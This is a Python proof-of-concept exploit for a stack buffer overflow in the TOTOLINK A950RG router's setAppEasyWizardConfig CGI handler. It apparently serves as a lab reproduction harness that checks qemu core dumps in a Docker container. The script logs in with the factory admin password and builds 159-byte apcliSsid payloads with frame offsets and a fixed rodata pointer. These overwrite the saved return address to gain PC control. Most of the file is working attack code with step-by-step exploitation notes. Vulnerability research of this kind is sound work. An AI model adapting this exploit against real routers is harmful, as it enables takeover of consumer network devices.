#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-121597 -- TOTOLINK A950RG stack buffer overflow in
`setting/setAppEasyWizardConfig` (lib/cste_modules/app.so @0x3800).

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104
Component: lib/cste_modules/app.so -- setAppEasyWizardConfig @ 0x3800
           (MIPS32 LE, uClibc 0.9.33, non-PIE, no stack canary)
Reached via: POST /cgi-bin/cstecgi.cgi {"topicurl":"setting/setAppEasyWizardConfig"}
             lighttpd 1.4.20 -> cstecgi.cgi -> MQTT -> cste_sub -> app.so

The bug
-------
`functionType` selects the AP-client (repeater) branch, and `apcliSsid` /
`rootSsid` are read with websGetVar() (no length limit).  The values are
copied / formatted into `char dest[12]` at [sp+0x50] with unbounded
strcpy/sprintf:

    sprintf(dest, "%s_5G",   rootSsid)                0x4634   (rootFlag == 1)
    sprintf(dest, "%s_2.4G", apcliSsid)               0x481C   (rootFlag != 1, len < 0x1b)
    strcpy (dest, apcliSsid)                          0x4834   (rootFlag != 1, len >= 0x1b)
    sprintf(dest, "%s_5G",   apcliSsid)               0x48B8   (rootFlag == 1 second path)
    strcpy (dest, apcliSsid)                          0x48D0

Frame: 0xF0; saved $ra at [sp+0xEC] = dest + 0x9C = 156 bytes.  A value of
157+ bytes overwrites $ra.  The frame also holds pointers that the handler
re-reads after the copy: [sp+0xAC] (`apcliBand` string pointer) is passed to
strcmp() right after the copy at 0x48B8..0x4928 -> an all-'A' payload makes
strcmp dereference 0x41414141 and crashes BEFORE the return, with
pc=0x2b421d30/ra=0x2b4859cc (strcmp).  To reach the saved-$ra return with a
marker the payload must keep every pointer slot that is read after the copy
valid.  For the apcliSsid / rootFlag!=1 path only [sp+0xAC] is read (strcmp
against "NONE" / "A/N" at 0x4904..0x4928; the result only decides whether to
call SetWlan_idx(1,...)).  Filling [sp+0xAC] with a JSON-string-safe pointer
to the readable C string "NONE" in app.so's rodata (guest address
0x2b487068 for this image, bytes `68 70 48 2b`) keeps the handler alive to
its epilogue.

  payload[ 0..155]  'A'          fills dest + frame
  payload[ 92.. 95] 0x2b487068   [sp+0xAC] -> "NONE" (valid string pointer)
  payload[156..158] 'BBB'        saved $ra = 0x00424242 (NUL terminator)
  -> epilogue `lw ra,0xec(sp); jr ra` -> pc == ra == 0x00424242 (PC control)

Why 159 (0x424242) and not 160 ('BBBB')
----------------------------------------
The JSON string is NUL-terminated at payload[159], and the NUL lands on the
LOW byte of the saved argument slot [sp+0xF0] (the `websSetCfgResponse` a1
argument / request context pointer, which sits right after saved $ra).  With
'BBBB' at 156..159 + NUL at 160, [sp+0xF0] becomes 0x4150b800 (low byte
zeroed) and the handler hangs in a futex inside websSetCfgResponse instead of
crashing.  'BBB' + NUL gives ra=0x00424242 and the NUL is the terminator of
the overflowed string, leaving [sp+0xF0] intact -> clean SIGSEGV with
pc == ra == 0x00424242.  The public gist's 157-byte threshold is the same
arithmetic (dest+156 .. dest+159 = $ra).

Verified crash boundary (in this lab, 8 trials): apcliSsid 131 bytes and
below -> normal success response, no crash; 134/135/136+ -> SIGSEGV
(pc=0x2b2dd200, ra=0x00402db0: a corrupted frame slot read before return /
cste_sub callback).  The clean PC-control marker is at 159 bytes.
rootSsid (rootFlag=1) path: `sprintf(dest, "%s_5G", rootSsid)` at 0x4634;
it also overwrites saved $ra at 156; see REPORT for the measured detail.

Usage:
    python3 poc/cve_2026_121597.py --target 127.0.0.1:18106 \
        --container a950rg-121597

`--container` is required for a PASS verdict: the device only reveals the
crash via the qemu-user guest core (`/fw/core/qemu_cste_sub_*.core` in the
container, mounted from evidence/cores-121597 on the host).  Without it the
PoC can only observe HTTP (-> FAIL with explicit "no core") -- HTTP 200 is
NOT success.

Exit code 0 only on PASS.  Last stdout line is always
    REPRO_VERDICT: PASS|FAIL <evidence>
"""
import argparse
import json
import os
import re
import socket
import struct
import subprocess
import sys
import time

CGI_PATH = "/cgi-bin/cstecgi.cgi"
TOPIC = "setting/setAppEasyWizardConfig"
MARKER = 0x00424242   # 'BBB' + NUL terminator at payload[159]
RA_OFFSET = 156          # dest[12] @ sp+0x50 .. saved $ra @ sp+0xEC
RODATA_PTR_OFF = 0xAC - 0x50   # [sp+0xAC] apcliBand slot, offset from dest
# app.so guest rodata address of "NONE" (verified: module base 0x2b481000 +
# file offset 0x6068; bytes 68 70 48 2b = "hp H+" are JSON-string-safe).
APCLI_BAND_PTR = 0x2b487068
NONE_STR = "NONE"


def parse_target(s, default_port=18106):
    host = s
    port = default_port
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host:
        h, p = host.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    return host, port


def http_post(host, port, body, timeout=10.0):
    if isinstance(body, str):
        body = body.encode("latin1")
    req = (b"POST " + CGI_PATH.encode() + b" HTTP/1.0\r\n"
           b"Host: " + host.encode() + b"\r\n"
           b"Content-Type: text/plain\r\n"
           b"Connection: close\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n"
           b"\r\n" + body)
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    data = b""
    try:
        s.sendall(req)
        while True:
            c = s.recv(65536)
            if not c:
                break
            data += c
    except socket.timeout:
        pass
    finally:
        s.close()
    return data


def dexec(container, cmd, timeout=30):
    r = subprocess.run(["docker", "exec", container, "sh", "-c", cmd],
                       capture_output=True, timeout=timeout)
    return r.returncode, r.stdout, r.stderr


def parse_core(blob):
    """Parse qemu-user MIPS32 ELF32 core NT_PRSTATUS (word0=signo,
    words 24..55=GPRs r0..r31, word58=pc)."""
    if blob[:4] != b"\x7fELF" or blob[4] != 1:
        raise ValueError("not an ELF32 core")
    e_phoff = struct.unpack_from("<I", blob, 28)[0]
    e_phentsize = struct.unpack_from("<H", blob, 42)[0]
    e_phnum = struct.unpack_from("<H", blob, 44)[0]
    for i in range(e_phnum):
        o = e_phoff + i * e_phentsize
        p_type, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_flags, p_align = \
            struct.unpack_from("<IIIIIIII", blob, o)
        if p_type != 4:
            continue
        off, end = p_offset, p_offset + p_filesz
        while off < end:
            namesz, descsz, ntype = struct.unpack_from("<III", blob, off)
            off += 12
            off += (namesz + 3) & ~3
            desc = blob[off:off + descsz]
            off += (descsz + 3) & ~3
            if ntype == 1 and descsz >= 64 * 4:
                w = struct.unpack_from("<%dI" % (len(desc) // 4), desc, 0)
                gpr = list(w[24:24 + 32])
                return {"signo": w[0], "pc": w[58], "ra": gpr[31],
                        "sp": gpr[29], "gpr": gpr}
    raise ValueError("no NT_PRSTATUS in core")


def build_payload(n, marker=False):
    """Payload of n JSON-string bytes.

    n=159 marker: 'A'*156 + 'BBB' (saved $ra = 0x00424242) with the
    [sp+0xAC] pointer slot fixed; n<=156 filler with the slot fixed when the
    payload is long enough to reach it."""
    p = bytearray(b"A" * n)
    if n >= RODATA_PTR_OFF + 4:
        p[RODATA_PTR_OFF:RODATA_PTR_OFF + 4] = struct.pack("<I", APCLI_BAND_PTR)
    if marker and n >= RA_OFFSET + 3:
        p[RA_OFFSET:RA_OFFSET + 3] = b"BBB"
    assert all(0x20 <= c <= 0x7e and c not in (0x22, 0x5c) for c in p), \
        "payload must be JSON-string-safe"
    return bytes(p)


def main():
    ap = argparse.ArgumentParser(
        description="CVE-2026-121597 TOTOLINK A950RG setAppEasyWizardConfig overflow PoC")
    ap.add_argument("--target", default="127.0.0.1:18106")
    ap.add_argument("--container", default="a950rg-121597")
    ap.add_argument("--cores-dir", default=None,
                    help="host dir mounted at /fw/core (optional; read via docker exec otherwise)")
    ap.add_argument("--timeout", type=float, default=10.0)
    args = ap.parse_args()
    host, port = parse_target(args.target)
    ev = []

    can_inspect = False
    if args.container:
        rc, _, _ = dexec(args.container, "true")
        can_inspect = (rc == 0)
        if not can_inspect:
            print("[!] cannot docker exec into %s -- falling back to HTTP-only"
                  % args.container)

    def cores():
        if not can_inspect:
            return set()
        rc, out, _ = dexec(args.container,
                           "ls -1 /fw/core/qemu_cste_sub_*.core 2>/dev/null")
        return set(x.strip() for x in out.decode("latin1").splitlines() if x.strip())

    def get_token():
        """Factory admin login -> /tmp/cookie_key (== /fw/var/tmp/cookie_key)."""
        for _ in range(30):
            out = http_post(host, port,
                            b'{"topicurl":"setting/loginAuth","password":"admin"}',
                            timeout=4)
            if b"jump_page" in out and can_inspect:
                rc, o, _ = dexec(args.container, "cat /fw/var/tmp/cookie_key 2>/dev/null")
                t = o.decode("latin1").strip()
                if t:
                    return t
                # /tmp/cookie_key can be missing if login was answered before
                # the previous instance finished; fall through and retry
            elif b"jump_page" in out:
                return ""
            time.sleep(0.2)
        return ""

    def wait_core(before, timeout=3.0):
        t0 = time.time()
        while time.time() - t0 < timeout:
            new = cores() - before
            if new:
                name = sorted(new)[-1]
                return os.path.basename(name)
            time.sleep(0.05)
        return None

    def request(body_topic_json, timeout):
        return http_post(host, port, body_topic_json, timeout=timeout)

    print("CVE-2026-121597 TOTOLINK A950RG setAppEasyWizardConfig stack overflow")
    print("target = http://%s:%d%s  topic=%s" % (host, port, CGI_PATH, TOPIC))

    # --- step 0: reachability + session ---------------------------------
    try:
        out = request(b'{"topicurl":"setting/getLanguageCfg"}', args.timeout)
    except OSError as e:
        print("REPRO_VERDICT: FAIL target not reachable: %s" % e)
        return 1
    if not out:
        print("REPRO_VERDICT: FAIL no HTTP response from %s:%d" % (host, port))
        return 1
    tok = get_token()
    if not tok and not can_inspect:
        print("REPRO_VERDICT: FAIL cannot obtain session token via HTTP only")
        return 1
    print("[0] reachable; session token obtained: %s" % (tok[:8] + "..." if tok else "<none>"))

    # --- step 1: baseline (short apcliSsid) must NOT crash --------------
    print("[1] baseline: functionType=2 wifiIdx=1 rootFlag=0 apcliSsid=20*'A'")
    before = cores()
    body = json.dumps({"topicurl": TOPIC, "functionType": "2", "wifiIdx": "1",
                       "rootFlag": "0", "apcliSsid": "A" * 20,
                       "apcliEncrypType": NONE_STR, "token": tok}).encode()
    st = request(body, args.timeout)
    time.sleep(0.3)
    new_core = wait_core(before, 1.0)
    ok_base = new_core is None
    print("    HTTP %s (%d bytes); new core: %s"
          % (st.split(b"\r\n", 1)[0].decode("latin1", "replace"), len(st),
             new_core or "none"))
    ev.append("baseline=%s" % ("no-crash" if ok_base else "CRASHED"))

    # --- step 2: boundary probe (long filler, no marker) ----------------
    # pure long filler with pointer slot fixed: overwrites frame locals and
    # $ra, crashes before/at return (negative control for the marker).
    print("[2] boundary probe: apcliSsid=140*'A' with [sp+0xAC] fixed")
    before = cores()
    body = json.dumps({"topicurl": TOPIC, "functionType": "2", "wifiIdx": "1",
                       "rootFlag": "0",
                       "apcliSsid": build_payload(140, marker=False).decode("latin1"),
                       "apcliEncrypType": NONE_STR, "token": tok}).encode("latin1")
    st = request(body, args.timeout)
    c2 = wait_core(before, 2.0)
    r2 = None
    if c2 and can_inspect:
        rc, blob, _ = dexec(args.container, "cat /fw/core/%s" % c2, timeout=60)
        if rc == 0:
            r2 = parse_core(blob)
    print("    HTTP %d bytes; core: %s%s"
          % (len(st), c2 or "none",
             ("  signo=%d pc=0x%08x ra=0x%08x" % (r2["signo"], r2["pc"], r2["ra"]))
             if r2 else ""))
    # wait for the entrypoint to restart cste_sub and refresh the session
    time.sleep(1.2)
    for _ in range(30):
        tok = get_token()
        if tok:
            break
        time.sleep(0.2)
    ev.append("boundary140=%s" % ("crash" if c2 else "no-crash"))

    # --- step 3: marker: saved $ra = 0x00424242 -> PC control -----------
    print("[3] marker: apcliSsid = 'A'*156 + 'BBB' (+NUL terminator),"
          " [sp+0xAC] -> app.so \"NONE\" (0x%08x)" % APCLI_BAND_PTR)
    before = cores()
    body = json.dumps({"topicurl": TOPIC, "functionType": "2", "wifiIdx": "1",
                       "rootFlag": "0",
                       "apcliSsid": build_payload(159, marker=True).decode("latin1"),
                       "apcliEncrypType": NONE_STR, "token": tok}).encode("latin1")
    st = request(body, args.timeout)
    c3 = wait_core(before, 3.0)
    print("    HTTP %d bytes; new core: %s" % (len(st), c3 or "none"))
    ok = False
    if c3 and can_inspect:
        rc, blob, _ = dexec(args.container, "cat /fw/core/%s" % c3, timeout=60)
        if rc == 0:
            r = parse_core(blob)
            print("    core %s: signo=%d pc=0x%08x ra=0x%08x sp=0x%08x"
                  % (c3, r["signo"], r["pc"], r["ra"], r["sp"]))
            ev += ["core=%s" % c3, "signo=%d" % r["signo"],
                   "pc=0x%08x" % r["pc"], "ra=0x%08x" % r["ra"]]
            ok = (ok_base and r["signo"] == 11 and r["pc"] == MARKER
                  and r["ra"] == MARKER)
        else:
            ev.append("core-read-failed")
    elif not can_inspect:
        ev.append("no-container:crash-not-confirmed")

    if ok:
        print("REPRO_VERDICT: PASS authenticated POST setting/setAppEasyWizardConfig"
              " apcliSsid=159 bytes overwrote saved $ra of setAppEasyWizardConfig"
              " (app.so @0x3800) -> cste_sub SIGSEGV with PC/RA control"
              " (pc==ra==0x00424242; baseline 20 bytes no-crash) (%s)"
              % "; ".join(ev))
        return 0
    print("REPRO_VERDICT: FAIL crash/PC-control not confirmed (%s)" % "; ".join(ev))
    return 1


if __name__ == "__main__":
    sys.exit(main())
